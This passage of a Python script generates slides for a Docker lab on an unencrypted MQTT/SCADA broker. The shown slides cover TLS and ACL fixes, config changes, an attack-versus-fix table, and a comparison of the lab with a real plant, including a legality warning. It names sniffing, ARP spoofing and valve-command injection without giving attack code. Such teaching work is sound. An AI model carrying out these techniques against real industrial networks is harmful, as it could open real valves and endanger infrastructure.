<rect x="398" y="212" width="204" height="104" rx="8" fill="#EDEAE1" stroke="#1A1A1A" stroke-width="1.5"/>
<text x="500" y="231" text-anchor="middle" font-size="12.5" font-weight="700" letter-spacing=".04em" fill="#1A1A1A">MOUNTED IN THE BROKER</text>
<text x="416" y="254" font-family="Plex Mono,monospace" font-size="13" fill="#1A1A1A">/certs/server.crt</text>
<text x="416" y="273" font-family="Plex Mono,monospace" font-size="13" fill="#1A1A1A">/certs/server.key</text>
<text x="416" y="292" font-family="Plex Mono,monospace" font-size="13" fill="#1A1A1A">/certs/ca.crt</text>
<text x="416" y="311" font-family="Plex Mono,monospace" font-size="13" fill="#1A1A1A">/mosquitto/config/acl</text>
<line x1="552" y1="92" x2="856" y2="84" stroke="#1A1A1A" stroke-width="3" marker-end="url(#sah)"/>
<line x1="552" y1="128" x2="851" y2="180" stroke="#1A1A1A" stroke-width="3" marker-end="url(#sah)"/>
<rect x="682" y="81" width="16" height="12" rx="2.5" fill="#0B6B2E"/>
<path d="M686 81 V77 a4 4 0 0 1 8 0 V81" fill="none" stroke="#0B6B2E" stroke-width="2.4"/>
<circle cx="690" cy="88" r="1.4" fill="#fff"/>
<rect x="682" y="146" width="16" height="12" rx="2.5" fill="#0B6B2E"/>
<path d="M686 146 V142 a4 4 0 0 1 8 0 V146" fill="none" stroke="#0B6B2E" stroke-width="2.4"/>
<circle cx="690" cy="153" r="1.4" fill="#fff"/>
<text x="648" y="118" text-anchor="middle" font-family="Plex Mono,monospace" font-size="12.5" fill="#0B6B2E">TLS</text>
<rect x="862" y="60" width="42" height="44" rx="7" fill="#fff" stroke="#1A1A1A" stroke-width="3"/>
<path d="M867 90 q5 -6 9 0 t9 0 t9 0" fill="none" stroke="#1A1A1A" stroke-width="2"/>
<line x1="883" y1="52" x2="883" y2="60" stroke="#1A1A1A" stroke-width="3"/>
<text x="883" y="122" text-anchor="middle" font-weight="700" font-size="18" fill="#1A1A1A">plant</text>
<text x="883" y="140" text-anchor="middle" font-family="Plex Mono,monospace" font-size="12" fill="#1A1A1A">simulator_user</text>
<rect x="859" y="168" width="48" height="32" rx="3" fill="#fff" stroke="#1A1A1A" stroke-width="3"/>
<line x1="883" y1="200" x2="883" y2="208" stroke="#1A1A1A" stroke-width="3"/>
<line x1="873" y1="209" x2="893" y2="209" stroke="#1A1A1A" stroke-width="3" stroke-linecap="round"/>
<text x="883" y="228" text-anchor="middle" font-weight="700" font-size="18" fill="#1A1A1A">SCADA console</text>
<text x="883" y="246" text-anchor="middle" font-family="Plex Mono,monospace" font-size="12" fill="#1A1A1A">scada_user</text>
<line x1="724" y1="90" x2="724" y2="250" stroke="#B3121B" stroke-width="2" stroke-dasharray="2 5"/>
<circle cx="724" cy="266" r="13" fill="#fff" stroke="#B3121B" stroke-width="2.6"/>
<rect x="715" y="261" width="18" height="6" rx="3" fill="#B3121B"/>
<text x="724" y="298" text-anchor="middle" font-size="14" font-weight="700" fill="#1A1A1A">attacker on the wire</text>
<text x="724" y="317" text-anchor="middle" font-family="Plex Mono,monospace" font-size="12.5" fill="#0B6B2E">sees only ciphertext</text>
</svg>'''
slide(f'''<h1>Both fixes sit on the broker.</h1>
<p class="lead">The <span class="hl">plant</span> and the <span class="hl">console</span> keep their code and connect to port 8883 with <span class="mono">ca.crt</span>. On the broker, <span class="bd">TLS</span> encrypts the traffic and the <span class="bd">ACL</span> holds every account to its own topics.</p>
{SAFE_FIG}
<p class="note">On the wire the attacker now sees <span class="hl">only ciphertext</span>, and a stolen password can only do that account&rsquo;s own job.</p>''',
ref="broker/safe/mosquitto.conf", page=13)

# ---- 13 fix 1 TLS ----
slide('''<h1>Fix 1 &#183; TLS: no secret on the wire.</h1>
<p class="lead">The safe broker listens on 8883 with a certificate. The same sniff now catches only ciphertext:</p>
<div class="code sm">docker compose -f compose.safe.yaml up -d --build<br>
docker compose -f compose.safe.yaml exec ics-attacker /recon/against-safe.sh</div>
<div class="box code sm"><span class="mut">readable MQTT passwords captured:</span> <span class="gn bd">0</span><br>
<span class="mut">TLS handshake records captured:</span> &nbsp;&nbsp;2 &nbsp;<span class="mut">(that is all the wire reveals now)</span></div>''',
ref="broker/safe/mosquitto.conf", page=13)

# ---- 14 fix 2 ACL ----
slide('''<h1>Fix 2 &#183; an ACL: least privilege.</h1>
<p class="lead">Each account may touch only the topics its job needs (<span class="mono">broker/acl</span>):</p>
<div class="code sm"><span class="bd">user simulator_user</span><br>
&nbsp;&nbsp;topic write ibis/water_filtration/system/#<br>
&nbsp;&nbsp;topic write ibis/water_filtration/water/#<br>
&nbsp;&nbsp;topic write ibis/water_filtration/components/#<br>
&nbsp;&nbsp;topic <span class="hl">read</span>&nbsp; ibis/water_filtration/commands/#</div>
<div class="box code sm" style="margin-top:18px"><span class="mut"># a leaked simulator_user tries to send a command</span><br>
inlet_valve before: 0 &nbsp;<span class="arrow">&rarr;</span>&nbsp; after: <span class="gn bd">0</span> &nbsp;<span class="mut">(the broker drops it)</span></div>
<p class="note"><span class="bd">Why this is least privilege:</span> each account gets only the topics its job needs, and <span class="hl">anything not listed is denied</span>. A stolen credential can only do its own job.</p>
<p class="note"><span class="bd">This is not RBAC.</span> The rules sit directly on each account, not on a role that accounts share. Mosquitto has roles only with its Dynamic Security plugin.</p>''',
ref="broker/acl", page=14)

# ---- 15 attack vs fix table ----
slide('''<h1>The same attack, two outcomes.</h1>
<table><thead><tr><th style="width:27%">The attacker tries to…</th><th style="width:37%">Vulnerable (1883)</th><th style="width:36%">Safe (8883, ACL)</th></tr></thead><tbody>
<tr><td>sniff the password</td><td class="bad">reads it in clear text</td><td class="ok">sees only encrypted bytes</td></tr>
<tr><td>read all plant data</td><td class="bad">logs in with the sniffed password, sees every topic</td><td class="ok">cannot log in: no password was sniffed</td></tr>
<tr><td>inject a command</td><td class="bad">the valve opens</td><td class="ok">dropped by the ACL</td></tr>
</tbody></table>
<p class="note">Same Kali box, same steps. <span class="mono">against-safe.sh</span> runs them against the safe broker.</p>''',
ref="attacker/scripts/against-safe.sh", page=15)

# ---- 16 the fix in config ----
slide('''<h1>The fix is a handful of config lines.</h1>
<p class="bd rd" style="font-size:19px;margin-bottom:6px">vulnerable &#183; broker/vulnerable/mosquitto.conf</p>
<div class="code sm">listener <span class="hl">1883</span><br>
password_file /mosquitto/config/passwd</div>
<p class="bd gn" style="font-size:19px;margin:22px 0 6px">safe &#183; broker/safe/mosquitto.conf</p>
<div class="code sm">listener <span class="hl">8883</span><br>
password_file /mosquitto/config/passwd<br>
<span class="gn">cafile</span> /certs/ca.crt &nbsp;<span class="gn">certfile</span> /certs/server.crt &nbsp;<span class="gn">keyfile</span> /certs/server.key<br>
<span class="gn">tls_version</span> tlsv1.3<br>
<span class="gn">acl_file</span> /mosquitto/config/acl</div>''',
ref="broker/", page=16)

# ---- 17 the lab vs a real plant ----
slide('''<h1>The lab vs. a real plant.</h1>
<table><thead><tr><th style="width:24%"></th><th style="width:36%">In this lab (Docker)</th><th style="width:40%">In a real plant</th></tr></thead><tbody>
<tr><td>the network</td><td>the internal Docker network <span class="mono">plant</span></td><td>the plant&rsquo;s switch, one segment (VLAN)</td></tr>
<tr><td>the attacker</td><td>the <span class="mono">ics-attacker</span> container</td><td>an infected laptop, or a device plugged into a spare port</td></tr>
<tr><td>rights to spoof and sniff</td><td>given with <span class="mono">cap_add: NET_ADMIN, NET_RAW</span></td><td>just <span class="mono">sudo</span> on the attacker&rsquo;s own device</td></tr>
<tr><td>what can stop ARP spoofing</td><td>nothing</td><td>a managed switch, if Dynamic ARP Inspection is on</td></tr>
<tr><td>&ldquo;open the valve&rdquo;</td><td>a number changes in the digital twin</td><td class="bad">a real valve opens</td></tr>
</tbody></table>
<p class="note">Spoofing and sniffing a network you do not own is <span class="hl">illegal</span>. Do it only here, in the lab.</p>''',
ref="compose.yaml", page=17)

# ---- 18 go deeper ----
slide('''<h1>Where to go deeper.</h1>
<ul class="blist">
<li><span class="bd">MQTT security:</span> TLS on 8883, per-client ACLs, and client certificates instead of passwords (mutual TLS).</li>
<li><span class="bd">MITRE ATT&amp;CK for ICS:</span> the steps of this attack, by name: Network Sniffing, Adversary-in-the-Middle, Unauthorized Command Message. <a href="https://attack.mitre.org/matrices/ics/" class="mono" style="color:inherit;text-decoration:underline">attack.mitre.org/matrices/ics</a></li>
<li><span class="bd">Public brokers:</span> if a plant broker bridges its command topics to a public broker like <span class="mono">broker.hivemq.com</span>, anyone on the internet can send commands.</li>
</ul>''',
ref="docs/writeups/03-unencrypted-mqtt.md", page=18)

# ---- 19 thank you ----
slide('''<h1>Thank you.</h1>
<p class="mut" style="font-size:24px;margin-bottom:14px">When you are done, stop the lab:</p>
<div class="code">docker compose down -v<br>docker compose -f compose.safe.yaml down -v</div>
<div class="repo" style="color:#7A7A75">github.com/nemanjaASE/mithridates</div>''',
ref="", page=19, cls="dark")

# --- 1) print deck: one page per slide, for rendering to PDF with Chromium ---
pdf_html = (f'<!doctype html><html lang="en"><head><meta charset="utf-8">'
            f'<title>ics-demo: sniffing an unencrypted SCADA network</title>'
            f'<style>{CSS}</style></head><body>{"".join(slides)}</body></html>')
(HERE / "deck.html").write_text(pdf_html, encoding="utf-8")

# --- 2) web deck: the same slides as scaling cards, for publishing as an Artifact ---
ARTIFACT_CSS = """
:root{color-scheme:dark}
html,body{height:auto;margin:0}
body{background:#17160F;color:#e8e6df;-webkit-text-size-adjust:100%;
padding-left:max(16px,env(safe-area-inset-left,0px));padding-right:max(16px,env(safe-area-inset-right,0px))}
.top{max-width:1180px;margin:0 auto;display:flex;align-items:center;justify-content:space-between;
padding:20px 2px 4px}
.top .nm{display:flex;align-items:center;gap:10px;font-weight:700;font-size:16px;color:#e8e6df}
.top .nm svg{width:22px;height:22px}
.top .hint{font-family:'Plex Mono',monospace;font-size:12px;color:#8c897d}
.deck{max-width:1180px;margin:0 auto;display:flex;flex-direction:column;gap:26px;padding-block:16px 60px}
.frame{width:100%;aspect-ratio:1280/720;position:relative;border-radius:12px;overflow:hidden;
background:#F7F5EF;box-shadow:0 10px 30px rgba(0,0,0,.45)}
.frame .slide{position:absolute;top:0;left:0;transform-origin:top left;padding:60px 72px}
"""
FIT = ("<script>(function(){function f(){document.querySelectorAll('.frame').forEach(function(fr){"
       "var s=fr.querySelector('.slide');if(s)s.style.transform='scale('+(fr.clientWidth/1280)+')';});}"
       "window.addEventListener('resize',f);window.addEventListener('load',f);"
       "if(document.readyState!=='loading')f();else document.addEventListener('DOMContentLoaded',f);})();</script>")
frames = "".join(f'<div class="frame">{s}</div>' for s in slides)
art = (f'<meta name="claude:viewport-fit-sides" content="cover">'
       f'<title>ics-demo slides</title><style>{CSS}{ARTIFACT_CSS}</style>'
       f'<header class="top"><span class="nm">{CUP} Mithridates &middot; ics-demo</span>'
       f'<span class="hint">live preview</span></header>'
       f'<div class="deck">{frames}</div>{FIT}')
(HERE / "artifact.html").write_text(art, encoding="utf-8")
print(f"wrote deck.html (PDF) and artifact.html ({len(art)//1024} KB), {len(slides)} slides")
